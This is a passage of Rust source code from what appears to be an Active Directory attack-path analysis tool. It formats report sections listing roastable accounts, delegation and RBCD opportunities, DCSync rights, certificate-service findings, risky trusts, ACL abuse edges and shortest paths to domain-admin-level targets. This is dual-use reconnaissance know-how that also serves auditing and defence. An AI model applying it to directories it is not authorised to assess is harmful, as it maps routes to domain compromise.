        marked = blood_mark_owned_name(&marked, &name);
    }
    marked
}

fn blood_mark_owned_name(text: &str, name: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut rest = text;
    while let Some(pos) = rest.find(name) {
        out.push_str(&rest[..pos]);
        out.push_str(name);
        let after_name = &rest[pos + name.len()..];
        if !after_name.starts_with(" [!!]") {
            out.push_str(" [!!]");
        }
        rest = after_name;
    }
    out.push_str(rest);
    out
}

fn append_blood_section(out: &mut String, title: &str, lines: Vec<String>) {
    out.push_str("###########################################################\n");
    out.push_str(&format!("[*] {title}\n"));
    out.push_str("###########################################################\n\n");
    if lines.is_empty() {
        out.push_str("[-] No entries found\n\n");
    } else {
        for line in lines {
            out.push_str(&line);
            out.push('\n');
        }
        out.push('\n');
    }
}

fn blood_relationship_line(
    src: NodeId,
    relationship: impl Into<String>,
    dst: NodeId,
    text: impl Into<String>,
) -> BloodRelationshipLine {
    BloodRelationshipLine {
        src,
        relationship: relationship.into(),
        dst,
        text: text.into(),
    }
}

fn blood_relationship_output_lines(
    graph: &Graph,
    entries: Vec<BloodRelationshipLine>,
    output: BloodRelationshipOutput,
) -> Vec<String> {
    match output {
        BloodRelationshipOutput::Compressed => compress_blood_relationship_lines(graph, entries),
        BloodRelationshipOutput::Full => entries.into_iter().map(|entry| entry.text).collect(),
    }
}

fn compress_blood_relationship_lines(
    graph: &Graph,
    entries: Vec<BloodRelationshipLine>,
) -> Vec<String> {
    compress_blood_relationship_entries(graph, entries).lines
}

fn compress_blood_relationship_entries(
    graph: &Graph,
    entries: Vec<BloodRelationshipLine>,
) -> CompressedTextLines {
    let mut groups = BTreeMap::<(NodeId, String), Vec<usize>>::new();
    for (idx, entry) in entries.iter().enumerate() {
        groups
            .entry((entry.src, entry.relationship.clone()))
            .or_default()
            .push(idx);
    }

    let mut emitted = BTreeSet::<(NodeId, String)>::new();
    let mut lines = Vec::new();
    let mut hidden = BTreeMap::new();
    for entry in &entries {
        let key = (entry.src, entry.relationship.clone());
        let Some(group) = groups.get(&key) else {
            continue;
        };
        if group.len() < RELATIONSHIP_COMPRESSION_TRIGGER {
            lines.push(entry.text.clone());
            continue;
        }
        if !emitted.insert(key) {
            continue;
        }
        let mut visible = group.clone();
        visible.sort_by(|left, right| {
            let left_entry = &entries[*left];
            let right_entry = &entries[*right];
            relationship_target_cmp(graph, left_entry.dst, right_entry.dst)
                .then_with(|| left_entry.text.cmp(&right_entry.text))
                .then_with(|| left.cmp(right))
        });
        lines.extend(
            visible
                .iter()
                .take(RELATIONSHIP_COMPRESSION_VISIBLE_LIMIT)
                .map(|entry_idx| entries[*entry_idx].text.clone()),
        );
        let hidden_lines = visible
            .iter()
            .skip(RELATIONSHIP_COMPRESSION_VISIBLE_LIMIT)
            .map(|entry_idx| entries[*entry_idx].text.clone())
            .collect::<Vec<_>>();
        let summary_idx = lines.len();
        lines.push(hidden_relationships_line(hidden_lines.len()));
        hidden.insert(summary_idx, hidden_lines);
    }
    CompressedTextLines { lines, hidden }
}

fn blood_shortest_paths_to_high_value_lines(graph: &Graph) -> Vec<String> {
    let target_tiers = ui_tier_zero_target_priorities(graph);
    let starts = ui_non_high_value_path_starts(ui_default_path_starts(graph), &target_tiers);
    let paths = ui_prioritized_tier_zero_paths(graph, &starts, &target_tiers, 8, 25);
    paths
        .iter()
        .map(|path| {
            format!(
                "[+] Path length {} : {}",
                path.length,
                blood_path_signature(graph, path)
            )
        })
        .collect()
}

fn blood_path_signature(graph: &Graph, path: &PathResult) -> String {
    let Some(first) = path.nodes.first() else {
        return "<empty path>".to_owned();
    };
    let mut out = node_display_name(graph, *first);
    for step in &path.steps {
        out.push_str(&format!(
            " --{}--> {}",
            step.kind,
            node_display_name(graph, step.dst)
        ));
    }
    out
}

fn blood_adcs_summary_lines(graph: &Graph) -> Vec<String> {
    let findings = cert_esc_findings(graph);
    if findings.is_empty() {
        return Vec::new();
    }

    let mut counts = BTreeMap::<String, usize>::new();
    for finding in &findings {
        *counts.entry(finding.check.clone()).or_default() += 1;
    }

    let mut lines = counts
        .iter()
        .map(|(check, count)| format!("[+] {check}: {count} finding(s)"))
        .collect::<Vec<_>>();

    let mut detailed = findings
        .iter()
        .filter(|finding| finding.check != "Enrollment")
        .chain(
            findings
                .iter()
                .filter(|finding| finding.check == "Enrollment"),
        )
        .filter_map(|finding| {
            let target = finding.target.as_deref().or(finding.node_name.as_deref())?;
            let principal = finding.principal.as_deref().unwrap_or("-");
            Some((
                finding.check.as_str(),
                principal,
                target,
                finding.reason.as_str(),
            ))
        })
        .collect::<Vec<_>>();
    detailed.sort_unstable();

    let mut seen = BTreeSet::new();
    for (check, principal, target, reason) in detailed {
        let key = format!("{check}|{principal}|{target}|{reason}");
        if !seen.insert(key) {
            continue;
        }
        if lines.len() >= 24 {
            lines.push("[+] ... additional ADCS findings omitted".to_owned());
            break;
        }
        lines.push(format!("[+] {check}: {principal} --> {target} ({reason})"));
    }
    lines
}

fn blood_trust_path_entries(graph: &Graph) -> Vec<BloodRelationshipLine> {
    let mut entries = graph
        .edges
        .iter()
        .filter(|edge| blood_is_trust_edge(edge.kind))
        .map(|edge| {
            let relationship = ui_edge_display_kind(graph, edge.id);
            let target =
                ui_edge_string_prop(graph, edge.id, &["TargetDomainName", "target_domain_name"])
                    .filter(|name| !name.trim().is_empty())
                    .unwrap_or_else(|| node_display_name(graph, edge.dst));
            let risks = blood_trust_risk_labels(graph, edge.id);
            let text = if risks.is_empty() {
                format!(
                    "[+] {} : {} --> {}",
                    relationship,
                    node_display_name(graph, edge.src),
                    target
                )
            } else {
                format!(
                    "[+] {} : {} --> {} [{}]",
                    relationship,
                    node_display_name(graph, edge.src),
                    target,
                    risks.join(", ")
                )
            };
            blood_relationship_line(edge.src, relationship.clone(), edge.dst, text)
        })
        .collect::<Vec<_>>();
    entries.sort_by(|left, right| left.text.cmp(&right.text));
    entries
}

fn blood_is_trust_edge(kind: EdgeKind) -> bool {
    matches!(
        kind,
        EdgeKind::SameForestTrust | EdgeKind::CrossForestTrust | EdgeKind::TrustedBy
    )
}

fn blood_trust_risk_labels(graph: &Graph, edge_id: EdgeId) -> Vec<&'static str> {
    let mut labels = Vec::new();
    if ui_edge_bool_prop(
        graph,
        edge_id,
        &[
            "sidfiltering",
            "sidfilteringenabled",
            "sidfilteringquarantined",
        ],
    ) == Some(false)
    {
        labels.push("SID filtering disabled");
    }
    if ui_edge_bool_prop(
        graph,
        edge_id,
        &["selectiveauthentication", "selectiveauth"],
    ) == Some(false)
    {
        labels.push("selective authentication disabled");
    }
    if ui_edge_bool_prop(graph, edge_id, &["tgtdelegationenabled", "tgtdelegation"]) == Some(true) {
        labels.push("TGT delegation enabled");
    }
    labels
}

fn blood_domain_admin_lines(
    graph: &Graph,
    admin_groups: &BTreeSet<NodeId>,
    admin_users: &BTreeSet<NodeId>,
) -> Vec<String> {
    let mut lines = Vec::new();
    for id in admin_groups {
        lines.push(format!(
            "[+] Domain admins (group) \t: {}",
            node_display_name(graph, *id)
        ));
    }
    for id in admin_users {
        let status = node_enabled_label(graph, *id);
        lines.push(format!(
            "[+] Domain admins ({status}) \t: {} [{}]",
            node_display_name(graph, *id),
            blood_lastlog_label(graph, *id)
        ));
    }
    lines
}

fn blood_spn_lines(graph: &Graph, restrict_to: Option<&BTreeSet<NodeId>>) -> Vec<String> {
    graph
        .nodes
        .iter()
        .filter(|node| node.kind == NodeKind::User)
        .filter(|node| node.flags.contains(NodeFlags::KERBEROASTABLE))
        .filter(|node| restrict_to.is_none_or(|ids| ids.contains(&node.id)))
        .map(|node| {
            let status = node_enabled_label(graph, node.id);
            let suffix = blood_node_tags(graph, node.id);
            if suffix.is_empty() {
                format!(
                    "[+] SPN ({status}) \t: {}",
                    node_display_name(graph, node.id)
                )
            } else {
                format!(
                    "[+] SPN ({status}) \t: {} [{}]",
                    node_display_name(graph, node.id),
                    suffix.join(", ")
                )
            }
        })
        .collect()
}

fn blood_asrep_lines(graph: &Graph, restrict_to: Option<&BTreeSet<NodeId>>) -> Vec<String> {
    graph
        .nodes
        .iter()
        .filter(|node| node.kind == NodeKind::User)
        .filter(|node| node.flags.contains(NodeFlags::ASREP_ROASTABLE))
        .filter(|node| restrict_to.is_none_or(|ids| ids.contains(&node.id)))
        .map(|node| {
            let status = node_enabled_label(graph, node.id);
            format!(
                "[+] AS-REP ({status}) \t: {} [{}]",
                node_display_name(graph, node.id),
                blood_lastlog_label(graph, node.id)
            )
        })
        .collect()
}

fn blood_unconstrained_user_lines(graph: &Graph) -> Vec<String> {
    graph
        .nodes
        .iter()
        .filter(|node| node.kind == NodeKind::User)
        .filter(|node| {
            blood_bool_prop(
                graph,
                node.id,
                &["unconstraineddelegation", "trustedfordelegation"],
            )
        })
        .map(|node| {
            let status = node_enabled_label(graph, node.id);
            format!(
                "[+] Unconstrained user ({status}) \t: {}",
                node_display_name(graph, node.id)
            )
        })
        .collect()
}

fn blood_constrained_entries(graph: &Graph, kind: NodeKind) -> Vec<BloodRelationshipLine> {
    graph
        .edges
        .iter()
        .filter(|edge| edge.kind == EdgeKind::AllowedToDelegate)
        .filter(|edge| graph.node(edge.src).is_some_and(|node| node.kind == kind))
        .map(|edge| {
            let relationship = ui_edge_display_kind(graph, edge.id);
            blood_relationship_line(
                edge.src,
                relationship.clone(),
                edge.dst,
                format!(
                    "[+] Constrained {} \t: {} --> {} --> {}",
                    kind,
                    node_display_name(graph, edge.src),
                    relationship,
                    node_display_name(graph, edge.dst)
                ),
            )
        })
        .collect()
}

fn blood_unconstrained_computer_lines(graph: &Graph, dc: bool) -> Vec<String> {
    graph
        .nodes
        .iter()
        .filter(|node| node.kind == NodeKind::Computer)
        .filter(|node| {
            let is_dc = graph.is_effective_domain_controller(node.id);
            is_dc == dc
                && blood_bool_prop(
                    graph,
                    node.id,
                    &["unconstraineddelegation", "trustedfordelegation"],
                )
        })
        .map(|node| {
            let status = node_enabled_label(graph, node.id);
            let os = blood_string_prop(graph, node.id, &["operatingsystem", "os"])
                .unwrap_or_else(|| "unknown OS".to_owned());
            let label = if dc {
                "Unconstrained computer (DC)"
            } else {
                "Unconstrained computer"
            };
            format!(
                "[+] {label} ({status}) \t: {} [{}]",
                node_display_name(graph, node.id),
                os
            )
        })
        .collect()
}

#[cfg(test)]
fn blood_configure_rbcd_lines(graph: &Graph) -> Vec<String> {
    compress_blood_relationship_lines(graph, blood_configure_rbcd_entries(graph))
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum BloodRbcdCapability {
    DirectAttributeWrite,
    BroadComputerControl,
    IndirectAclTakeover,
}

impl BloodRbcdCapability {
    fn from_edge_kind(kind: EdgeKind) -> Option<Self> {
        match kind {
            EdgeKind::AddAllowedToAct | EdgeKind::WriteAccountRestrictions => {
                Some(Self::DirectAttributeWrite)
            }
            EdgeKind::GenericAll | EdgeKind::GenericWrite => Some(Self::BroadComputerControl),
            EdgeKind::Owns
            | EdgeKind::WriteDacl
            | EdgeKind::WriteOwner
            | EdgeKind::WriteOwnerRaw => Some(Self::IndirectAclTakeover),
            _ => None,
        }
    }

    fn label(self) -> &'static str {
        match self {
            Self::DirectAttributeWrite => "direct attribute write",
            Self::BroadComputerControl => "broad computer control",
            Self::IndirectAclTakeover => "indirect ACL takeover",
        }
    }
}

fn blood_configure_rbcd_entries(graph: &Graph) -> Vec<BloodRelationshipLine> {
    graph
        .edges
        .iter()
        .filter(|edge| {
            graph
                .node(edge.dst)
                .is_some_and(|node| node.kind == NodeKind::Computer)
        })
        .filter(|edge| !blood_is_default_admin_principal(graph, edge.src))
        .filter_map(|edge| {
            let capability = BloodRbcdCapability::from_edge_kind(edge.kind)?;
            let relationship = ui_edge_display_kind(graph, edge.id);
            Some(blood_relationship_line(
                edge.src,
                relationship.clone(),
                edge.dst,
                format!(
                    "[+] RBCD ({}) : configure from {} --> {} --> {}",
                    capability.label(),
                    node_display_name(graph, edge.src),
                    relationship,
                    node_display_name(graph, edge.dst)
                ),
            ))
        })
        .collect()
}

fn blood_dcsync_entries(
    graph: &Graph,
    admin_members: &BTreeSet<NodeId>,
) -> Vec<BloodRelationshipLine> {
    graph
        .edges
        .iter()
        .filter(|edge| {
            matches!(
                edge.kind,
                EdgeKind::GetChanges | EdgeKind::GetChangesAll | EdgeKind::GetChangesInFilteredSet
            )
        })
        .filter(|edge| {
            graph
                .node(edge.src)
                .is_some_and(|node| matches!(node.kind, NodeKind::User | NodeKind::Computer))
        })
        .filter(|edge| !admin_members.contains(&edge.src))
        .filter(|edge| !blood_is_default_admin_principal(graph, edge.src))
        .map(|edge| {
            let relationship = ui_edge_display_kind(graph, edge.id);
            blood_relationship_line(
                edge.src,
                relationship.clone(),
                edge.dst,
                format!(
                    "[+] DCSYNC : {} --> {} --> {}",
                    node_display_name(graph, edge.src),
                    relationship,
                    node_display_name(graph, edge.dst)
                ),
            )
        })
        .collect()
}

#[cfg(test)]
fn blood_edge_lines(
    graph: &Graph,
    label: &str,
    kinds: &[EdgeKind],
    src_kind: Option<NodeKind>,
) -> Vec<String> {
    compress_blood_relationship_lines(graph, blood_edge_entries(graph, label, kinds, src_kind))
}

fn blood_edge_entries(
    graph: &Graph,
    label: &str,
    kinds: &[EdgeKind],
    src_kind: Option<NodeKind>,
) -> Vec<BloodRelationshipLine> {
    graph
        .edges
        .iter()
        .filter(|edge| kinds.contains(&edge.kind))
        .filter(|edge| {
            src_kind.is_none_or(|kind| graph.node(edge.src).is_some_and(|node| node.kind == kind))
        })
        .filter(|edge| !blood_is_default_admin_principal(graph, edge.src))
        .map(|edge| {
            let relationship = ui_edge_display_kind(graph, edge.id);
            blood_relationship_line(
                edge.src,
                relationship.clone(),
                edge.dst,
                format!(
                    "[+] {label} : {} --> {} --> {}",
                    node_display_name(graph, edge.src),
                    relationship,
                    node_display_name(graph, edge.dst)
                ),
            )
        })
        .collect()
}

#[cfg(test)]
fn blood_relationship_lines(
    graph: &Graph,
    src_kind: Option<NodeKind>,
    exclude_src: Option<&BTreeSet<NodeId>>,
    remote_management_memberof_only: bool,
) -> Vec<String> {
    compress_blood_relationship_lines(
        graph,
        blood_relationship_entries(
            graph,
            src_kind,
            exclude_src,
            remote_management_memberof_only,
        ),
    )
}

fn blood_relationship_entries(
    graph: &Graph,
    src_kind: Option<NodeKind>,
    exclude_src: Option<&BTreeSet<NodeId>>,
    remote_management_memberof_only: bool,
) -> Vec<BloodRelationshipLine> {
    let mut entries = graph
        .edges
        .iter()
        .filter(|edge| blood_relationship_edge(edge.kind))
        .filter(|edge| {
            src_kind.is_none_or(|kind| graph.node(edge.src).is_some_and(|node| node.kind == kind))
        })
        .filter(|edge| exclude_src.is_none_or(|ids| !ids.contains(&edge.src)))
        .filter(|edge| !blood_is_default_admin_principal(graph, edge.src))
        .filter(|edge| blood_relationship_is_reportable(graph, edge))
        .filter(|edge| {
            !remote_management_memberof_only
                || edge.kind != EdgeKind::MemberOf
                || blood_is_remote_management_users_group(graph, edge.dst)
        })
        .map(|edge| {
            let relationship = ui_edge_display_kind(graph, edge.id);
            blood_relationship_line(
                edge.src,
                relationship.clone(),
                edge.dst,
                format!(
                    "[+] ACL : {}--> {} --> {}",
                    node_display_name(graph, edge.src),
                    relationship,
                    node_display_name(graph, edge.dst)
                ),
            )
        })
        .collect::<Vec<_>>();

    if src_kind == Some(NodeKind::User) {
        entries.extend(blood_effective_local_access_lines(graph, exclude_src));
    }
    entries.sort_by(|left, right| left.text.cmp(&right.text));
    entries.dedup_by(|left, right| left.text.as_str() == right.text.as_str());
    entries
}

fn blood_relationship_edge(kind: EdgeKind) -> bool {
    matches!(
        kind,
        EdgeKind::MemberOf
            | EdgeKind::MemberOfLocalGroup
            | EdgeKind::AdminTo
            | EdgeKind::LocalToComputer
            | EdgeKind::ClaimSpecialIdentity
            | EdgeKind::GenericAll
            | EdgeKind::GenericWrite
            | EdgeKind::WriteAccountRestrictions
            | EdgeKind::WriteDacl
            | EdgeKind::WriteOwner
            | EdgeKind::WriteOwnerRaw
            | EdgeKind::Owns
            | EdgeKind::AddMember
            | EdgeKind::AddSelf
            | EdgeKind::ForceChangePassword
            | EdgeKind::CanRDP
            | EdgeKind::CanPSRemote
            | EdgeKind::ExecuteDCOM
            | EdgeKind::AllowedToDelegate
            | EdgeKind::AllowedToAct
            | EdgeKind::AddAllowedToAct
            | EdgeKind::AddKeyCredentialLink
            | EdgeKind::ReadLAPSPassword
            | EdgeKind::SyncLAPSPassword
            | EdgeKind::DumpSMSAPassword
            | EdgeKind::SQLAdmin
            | EdgeKind::AllExtendedRights
            | EdgeKind::GetChanges
            | EdgeKind::GetChangesAll
            | EdgeKind::GetChangesInFilteredSet
            | EdgeKind::ReadGMSAPassword
            | EdgeKind::WriteSPN
            | EdgeKind::WriteGPLink
            | EdgeKind::Enroll
            | EdgeKind::AutoEnroll
            | EdgeKind::ManageCA
            | EdgeKind::ManageCertificates
    )
}

fn blood_relationship_is_reportable(graph: &Graph, edge: &abh_schema::EdgeRecord) -> bool {
    match edge.kind {
        EdgeKind::LocalToComputer => {
            !blood_is_standard_local_group(graph, edge.src)
                && !blood_is_sid_only_group(graph, edge.src)
                && graph
                    .incoming_edges(edge.src)
                    .any(|incoming| incoming.kind == EdgeKind::MemberOfLocalGroup)
        }
        EdgeKind::MemberOf | EdgeKind::MemberOfLocalGroup => {
            blood_group_grants_additional_permissions(graph, edge.dst)
        }
        _ => true,
    }
}

fn blood_effective_local_access_lines(
    graph: &Graph,
    exclude_src: Option<&BTreeSet<NodeId>>,
) -> Vec<BloodRelationshipLine> {
    graph
        .edges
        .iter()
        .filter(|edge| edge.kind == EdgeKind::MemberOfLocalGroup)
        .filter(|edge| {
            graph
                .node(edge.src)
                .is_some_and(|node| node.kind == NodeKind::User)
        })
        .filter(|edge| exclude_src.is_none_or(|ids| !ids.contains(&edge.src)))
        .filter(|edge| !blood_is_default_admin_principal(graph, edge.src))
        .filter(|edge| blood_group_grants_additional_permissions(graph, edge.dst))
        .flat_map(|membership| {
            graph
                .outgoing_edges(membership.dst)
                .filter(|edge| edge.kind == EdgeKind::LocalToComputer)
                .filter_map(move |local_to_computer| {
                    let access_kind =
                        blood_local_group_effective_access_kind(graph, membership.dst);
                    if let Some(kind) = access_kind {
                        if graph
                            .outgoing_edges(membership.src)
                            .any(|edge| edge.kind == kind && edge.dst == local_to_computer.dst)
                        {
                            return None;
                        }
                    }
                    let relation = access_kind
                        .map(|kind| kind.as_str().to_owned())
                        .unwrap_or_else(|| {
                            format!(
                                "LocalToComputer via {}",
                                node_display_name(graph, membership.dst)
                            )
                        });
                    Some(blood_relationship_line(
                        membership.src,
                        relation.clone(),
                        local_to_computer.dst,
                        format!(
                            "[+] ACL : {}--> {} --> {}",
                            node_display_name(graph, membership.src),
                            relation,
                            node_display_name(graph, local_to_computer.dst)
                        ),
                    ))
                })
                .collect::<Vec<_>>()
        })
        .collect()
}

fn blood_local_group_effective_access_kind(graph: &Graph, id: NodeId) -> Option<EdgeKind> {
    let sid = blood_node_sid_or_object_id(graph, id)
        .map(str::to_ascii_uppercase)
        .unwrap_or_default();
    let name = blood_short_node_name(graph, id);
    if sid.ends_with("-544") || name == "ADMINISTRATORS" {
        Some(EdgeKind::AdminTo)
    } else if sid.ends_with("-555") || name == "REMOTE DESKTOP USERS" {
        Some(EdgeKind::CanRDP)
    } else if sid.ends_with("-562") || name == "DISTRIBUTED COM USERS" {
        Some(EdgeKind::ExecuteDCOM)
    } else if sid.ends_with("-580") || name == "REMOTE MANAGEMENT USERS" {
        Some(EdgeKind::CanPSRemote)
    } else {
        None
    }
}

fn blood_is_standard_local_group(graph: &Graph, id: NodeId) -> bool {
    graph
        .node(id)
        .is_some_and(|node| node.kind == NodeKind::Group)
        && (blood_node_sid_or_object_id(graph, id)
            .is_some_and(|sid| sid.to_ascii_uppercase().contains("-S-1-5-32-"))
            || matches!(
                blood_short_node_name(graph, id).as_str(),
                "ACCESS CONTROL ASSISTANCE OPERATORS"
                    | "ACCOUNT OPERATORS"
                    | "ADMINISTRATORS"
                    | "BACKUP OPERATORS"
                    | "CERTIFICATE SERVICE DCOM ACCESS"
                    | "CRYPTOGRAPHIC OPERATORS"
                    | "DISTRIBUTED COM USERS"
                    | "EVENT LOG READERS"
                    | "GUESTS"
                    | "HYPER-V ADMINISTRATORS"
                    | "IIS_IUSRS"
                    | "INCOMING FOREST TRUST BUILDERS"
                    | "NETWORK CONFIGURATION OPERATORS"
                    | "PERFORMANCE LOG USERS"
                    | "PERFORMANCE MONITOR USERS"
                    | "PRE-WINDOWS 2000 COMPATIBLE ACCESS"
                    | "PRINT OPERATORS"
                    | "RDS ENDPOINT SERVERS"
                    | "RDS MANAGEMENT SERVERS"
                    | "RDS REMOTE ACCESS SERVERS"
                    | "REMOTE DESKTOP USERS"
                    | "REMOTE MANAGEMENT USERS"
                    | "REPLICATORS"
                    | "SERVER OPERATORS"
                    | "STORAGE REPLICA ADMINISTRATORS"
                    | "TERMINAL SERVER LICENSE SERVERS"
                    | "USERS"
                    | "WINDOWS AUTHORIZATION ACCESS GROUP"
            ))
}

fn blood_is_sid_only_group(graph: &Graph, id: NodeId) -> bool {
    let name = graph.node_name(id).trim();
    name.starts_with("S-1-") || name.starts_with("s-1-")
}

fn blood_group_grants_additional_permissions(graph: &Graph, id: NodeId) -> bool {
    let sid = blood_node_sid_or_object_id(graph, id)
        .map(str::to_ascii_uppercase)
        .unwrap_or_default();
    let name = blood_short_node_name(graph, id);
    [
        "-544", "-548", "-549", "-550", "-551", "-555", "-562", "-575", "-576", "-577", "-578",
        "-580", "-582",
    ]
    .iter()
    .any(|rid| sid.ends_with(rid))
        || matches!(
            name.as_str(),
            "ACCOUNT OPERATORS"
                | "ADMINISTRATORS"
                | "BACKUP OPERATORS"
                | "DISTRIBUTED COM USERS"
                | "HYPER-V ADMINISTRATORS"
                | "PRINT OPERATORS"
                | "RDS ENDPOINT SERVERS"
                | "RDS MANAGEMENT SERVERS"
                | "RDS REMOTE ACCESS SERVERS"
                | "REMOTE DESKTOP USERS"
                | "REMOTE MANAGEMENT USERS"
                | "SERVER OPERATORS"
                | "STORAGE REPLICA ADMINISTRATORS"
        )
}

fn blood_node_sid_or_object_id(graph: &Graph, id: NodeId) -> Option<&str> {
    graph
        .node(id)
        .and_then(|node| node.sid.or(node.object_id))
        .map(|sid| graph.str(sid))
}

fn blood_short_node_name(graph: &Graph, id: NodeId) -> String {
    graph
        .node_name(id)
        .split('@')
        .next()
        .unwrap_or_default()
        .trim()
        .to_ascii_uppercase()
}

fn blood_is_remote_management_users_group(graph: &Graph, id: NodeId) -> bool {
    graph
        .node(id)
        .is_some_and(|node| node.kind == NodeKind::Group)
        && graph
            .node_name(id)
            .split('@')
            .next()
            .unwrap_or_default()
            .trim()
            .eq_ignore_ascii_case("REMOTE MANAGEMENT USERS")
}

fn append_blood_stats_section(out: &mut String, graph: &Graph, admin_users: &BTreeSet<NodeId>) {
    let users = graph
        .nodes
        .iter()
        .filter(|node| node.kind == NodeKind::User)
        .map(|node| node.id)
        .collect::<Vec<_>>();
    let computers = graph
        .nodes
        .iter()
        .filter(|node| node.kind == NodeKind::Computer)
        .map(|node| node.id)
        .collect::<Vec<_>>();
    let enabled_users = users
        .iter()
        .filter(|id| node_is_enabled(graph, **id))
        .count();
    let disabled_users = users.len().saturating_sub(enabled_users);
    let not_logged_all = users
        .iter()
        .filter(|id| {
            blood_time_older_than_days(graph, **id, &["lastlogontimestamp", "lastlogon"], 183)
        })
        .count();
    let not_logged_enabled = users
        .iter()
        .filter(|id| node_is_enabled(graph, **id))
        .filter(|id| {
            blood_time_older_than_days(graph, **id, &["lastlogontimestamp", "lastlogon"], 183)
        })
        .count();
    let pwd_1y = blood_pwd_older_count(graph, &users, 365);
    let pwd_2y = blood_pwd_older_count(graph, &users, 365 * 2);
    let pwd_5y = blood_pwd_older_count(graph, &users, 365 * 5);
    let pwd_10y = blood_pwd_older_count(graph, &users, 365 * 10);
    let spn = users
        .iter()
        .filter(|id| {
            graph
                .node(**id)
                .is_some_and(|node| node.flags.contains(NodeFlags::KERBEROASTABLE))
        })
        .count();
    let asrep = users
        .iter()
        .filter(|id| {
            graph
                .node(**id)
                .is_some_and(|node| node.flags.contains(NodeFlags::ASREP_ROASTABLE))
        })
        .count();
    let laps = computers
        .iter()
        .filter(|id| {
            graph
                .node(**id)
                .is_some_and(|node| node.flags.contains(NodeFlags::LAPS))
        })
        .count();

    let rows = vec![
        ("All users", None, users.len()),
        (
            "All users (enabed)",
            Some(percent(enabled_users, users.len())),
            enabled_users,
        ),
        (
            "All users (disabled)",
            Some(percent(disabled_users, users.len())),
            disabled_users,
        ),
        (
            "Users with 'domain admins' rights",
            Some(percent(admin_users.len(), enabled_users.max(1))),
            admin_users.len(),
        ),
        (
            "Not logged (all) since 6 months",
            Some(percent(not_logged_all, users.len())),
            not_logged_all,
        ),
        (
            "Not logged (enabled) since 6 months",
            Some(percent(not_logged_enabled, enabled_users)),
            not_logged_enabled,
        ),
        (
            "Password not changed > 1 y (enabled only)",
            Some(percent(pwd_1y, enabled_users)),
            pwd_1y,
        ),
        (
            "Password not changed > 2 y (enabled only)",
            Some(percent(pwd_2y, enabled_users)),
            pwd_2y,
        ),
        (
            "Password not changed > 5 y (enabled only)",
            Some(percent(pwd_5y, enabled_users)),
            pwd_5y,
        ),
        (
            "Password not changed > 10 y (enabled only)",
            Some(percent(pwd_10y, enabled_users)),
            pwd_10y,
        ),
        ("Users with SPN", Some(percent(spn, enabled_users)), spn),
        (
            "Users with AS REP ROAST",
            Some(percent(asrep, enabled_users)),
            asrep,
        ),
        ("All Computers", None, computers.len()),
        ("LAPS Computers", Some(percent(laps, computers.len())), laps),
    ];

    out.push_str("###########################################################\n");
    out.push_str("[*] Stats (all domains)\n");
    out.push_str("###########################################################\n\n");
    out.push_str("+--------------------------------------------+------------+-------+\n");
    out.push_str("|                Description                 | Percentage | Total |\n");
    out.push_str("+--------------------------------------------+------------+-------+\n");
    for (description, percentage, total) in rows {
        out.push_str(&format!(
            "| {:^42} | {:^10} | {:>5} |\n",
            description,
            percentage.unwrap_or_else(|| "N/A".to_owned()),
            total
        ));
    }
    out.push_str("+--------------------------------------------+------------+-------+\n");
}

fn blood_pwd_older_count(graph: &Graph, users: &[NodeId], days: u64) -> usize {
    users
        .iter()
        .filter(|id| node_is_enabled(graph, **id))
        .filter(|id| {
            blood_time_older_than_days(graph, **id, &["pwdlastset", "passwordlastset"], days)
        })
        .count()
}

fn blood_domain_admin_groups(graph: &Graph) -> BTreeSet<NodeId> {
    graph
        .nodes
        .iter()
        .filter(|node| node.kind == NodeKind::Group)
        .filter(|node| {
            let name = graph.node_name(node.id).to_ascii_uppercase();
            let sid = node
                .sid
                .or(node.object_id)
                .map(|sid| graph.str(sid))
                .unwrap_or_default();
            sid.ends_with("-512")
                || sid.ends_with("-519")
                || sid == "S-1-5-32-544"
                || name.contains("DOMAIN ADMINS@")
                || name.contains("ENTERPRISE ADMINS@")
                || name.contains("ADMINISTRATORS@")
        })
        .map(|node| node.id)
        .collect()
}

fn blood_is_default_admin_principal(graph: &Graph, id: NodeId) -> bool {
    let Some(node) = graph.node(id) else {
        return false;
    };
    if node.kind != NodeKind::Group {
        return false;
    }
    let sid = node
        .sid
        .or(node.object_id)
        .map(|sid| graph.str(sid))
        .unwrap_or_default();
    if is_default_admin_sid(sid) {
        return true;
    }
    let name = graph.node_name(id);
    let short_name = name
        .split('@')
        .next()
        .unwrap_or(name)
        .trim()
        .to_ascii_uppercase();
    matches!(
        short_name.as_str(),
        "ADMINISTRATORS"
            | "DOMAIN ADMINS"
            | "ENTERPRISE ADMINS"
            | "SCHEMA ADMINS"
            | "ACCOUNT OPERATORS"
            | "SERVER OPERATORS"
            | "PRINT OPERATORS"
            | "BACKUP OPERATORS"
            | "KEY ADMINS"
            | "ENTERPRISE KEY ADMINS"
            | "GROUP POLICY CREATOR OWNERS"
            | "DOMAIN CONTROLLERS"
            | "ENTERPRISE DOMAIN CONTROLLERS"
            | "READ-ONLY DOMAIN CONTROLLERS"
            | "ENTERPRISE READ-ONLY DOMAIN CONTROLLERS"
    )
}

fn is_default_admin_sid(sid: &str) -> bool {
    sid == "S-1-5-9"
        || sid.ends_with("-S-1-5-9")
        || sid == "S-1-5-32-544"
        || sid == "S-1-5-32-548"
        || sid == "S-1-5-32-549"
        || sid == "S-1-5-32-550"
        || sid == "S-1-5-32-551"
        || [
            "-512", "-516", "-517", "-518", "-519", "-520", "-521", "-526", "-527", "-498",
        ]
        .iter()
        .any(|rid| sid.ends_with(rid))
}

fn blood_recursive_members(graph: &Graph, roots: &BTreeSet<NodeId>) -> BTreeSet<NodeId> {
    let mut seen = roots.clone();
    let mut stack = roots.iter().copied().collect::<Vec<_>>();
    while let Some(node_id) = stack.pop() {
        for edge in graph.incoming_edges(node_id) {
            if edge.kind != EdgeKind::MemberOf {
                continue;
            }
            if seen.insert(edge.src) {
                stack.push(edge.src);
            }
        }
    }
    seen
}

fn node_is_enabled(graph: &Graph, id: NodeId) -> bool {
    graph.node_enabled(id) == Some(true)
}

fn node_enabled_label(graph: &Graph, id: NodeId) -> &'static str {
    match graph.node_enabled(id) {
        Some(true) => "enabled",
        Some(false) => "disabled",
        None => "unknown",
    }
}

fn blood_node_tags(graph: &Graph, id: NodeId) -> Vec<String> {
    let mut tags = Vec::new();
    if blood_bool_prop(graph, id, &["admincount"]) {
        tags.push("AdminCount".to_owned());
    }
    if graph
        .node(id)
        .is_some_and(|_| graph.has_effective_bitmap(id, "tier_zero"))
    {
        tags.push("Tier0".to_owned());
    }
    tags
}

fn blood_lastlog_label(graph: &Graph, id: NodeId) -> String {
